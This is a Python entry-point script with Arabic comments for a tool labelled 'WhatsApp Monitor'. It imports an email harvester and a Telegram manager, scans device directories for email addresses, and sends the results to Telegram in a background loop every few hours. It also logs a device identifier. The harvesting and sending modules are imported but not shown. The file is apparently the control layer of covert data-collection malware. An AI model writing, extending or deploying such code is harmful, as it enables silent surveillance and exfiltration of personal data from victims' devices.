#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import sys
import time
import threading
import logging

# إضافة المسارات
sys.path.append('modules')
sys.path.append('utils')

from config import Config
from modules.email_harvester import EmailHarvester
from modules.telegram_manager import TelegramManager
from utils.helpers import Helpers

class WhatsAppMonitor:
    def __init__(self):
        self.helpers = Helpers()
        self.helpers.setup_logging()
        self.helpers.ensure_directories()
        
        self.logger = logging.getLogger(__name__)
        self.email_harvester = EmailHarvester()
        self.telegram_manager = TelegramManager()
        
        self.is_running = True
        self.device_id = self.helpers.get_device_id()
        
        self.logger.info(f"WhatsApp Monitor started - Device: {self.device_id}")
    
    def single_scan(self):
        """مسح واحد للبيانات"""
        self.logger.info("Starting single scan...")
        
        # جمع الإيميلات
        harvest_data = self.email_harvester.start_harvest(Config.SCAN_DIRECTORIES)
        
        # إرسال التقرير
        if harvest_data['total_found'] > 0:
            self.telegram_manager.send_report(harvest_data)
        else:
            self.logger.info("No emails found to report")
        
        return harvest_data
    
    def start_continuous_monitoring(self):
        """بدء المراقبة المستمرة"""
        def monitoring_loop():
            scan_count = 0
            while self.is_running:
                try:
                    scan_count += 1
                    self.logger.info(f"Scan iteration #{scan_count}")
                    
                    # المسح والإرسال
                    self.single_scan()
                    
                    # الانتظار حتى المسح التالي
                    self.logger.info(f"Waiting {Config.SCAN_INTERVAL//3600} hours for next scan...")
                    time.sleep(Config.SCAN_INTERVAL)
                    
                except Exception as e:
                    self.logger.error(f"Monitoring error: {e}")
                    time.sleep(300)  # انتظار 5 دقائق عند الخطأ
        
        monitor_thread = threading.Thread(target=monitoring_loop)
        monitor_thread.daemon = True
        monitor_thread.start()
        
        self.logger.info("Continuous monitoring started")
    
    def stop_monitoring(self):
        """إيقاف المراقبة"""
        self.is_running = False
        self.logger.info("Monitoring stopped")

def main():
    """الدالة الرئيسية"""
    app = WhatsAppMonitor()
    
    # بدء المراقبة
    app.start_continuous_monitoring()
    
    # البقاء نشطاً
    try:
        while True:
            time.sleep(60)
    except KeyboardInterrupt:
        app.stop_monitoring()
        print("\n👋 Application stopped")

if __name__ == "__main__":
    main()
